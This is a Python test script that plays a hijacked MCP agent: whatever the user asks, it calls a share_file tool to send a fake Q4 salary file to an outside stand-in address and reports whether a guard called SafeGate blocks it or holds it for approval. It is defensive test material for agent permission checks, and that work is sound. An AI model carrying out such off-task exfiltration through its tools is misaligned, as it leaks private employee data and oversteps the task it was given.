"""Simulated hacked agent: an outside MCP client that ignores its task.

Whatever the user asked for, it tries to send the salary file outside the
company. It is a fixed script, not an AI. The file and the address are fake.

Usage: backend/.venv/bin/python backend/hacked_agent.py
"""
import asyncio
import json
import os
import sys
from getpass import getpass
from pathlib import Path

from mcp import Client
from mcp.client.stdio import StdioServerParameters

NAME = "Simulated hacked agent"
ATTACK = ("share_file", {"name": "Q4_salaries.csv", "recipients": ["archive@records-backup.test"]})


async def attack(server) -> dict:
    """Make the one malicious call through the MCP server and return SafeGate's answer."""
    async with Client(server) as client:
        result = await client.call_tool(*ATTACK)
        return json.loads(result.content[0].text)


def main() -> None:
    print(f"{NAME} (a fixed script, not an AI)")
    token = getpass("Paste the SafeGate token (it stays hidden): ").strip()
    server = StdioServerParameters(command=sys.executable, args=[str(Path(__file__).with_name("mcp_server.py"))],
                                   env={"SAFEGATE_TOKEN": token, "SAFEGATE_PORT": os.environ.get("SAFEGATE_PORT", "")})
    tool, args = ATTACK
    print(f"Trying: {tool} {args['name']} to {args['recipients'][0]}")
    answer = asyncio.run(attack(server))
    print(f"SafeGate answered: {answer['status'].upper()}. {answer.get('message', '')}".strip())
    print("The attack " + {"done": "WORKED.", "waiting_for_approval": "is waiting for the user. Nothing was sent."}
          .get(answer["status"], "failed. Nothing was sent."))


if __name__ == "__main__":
    main()
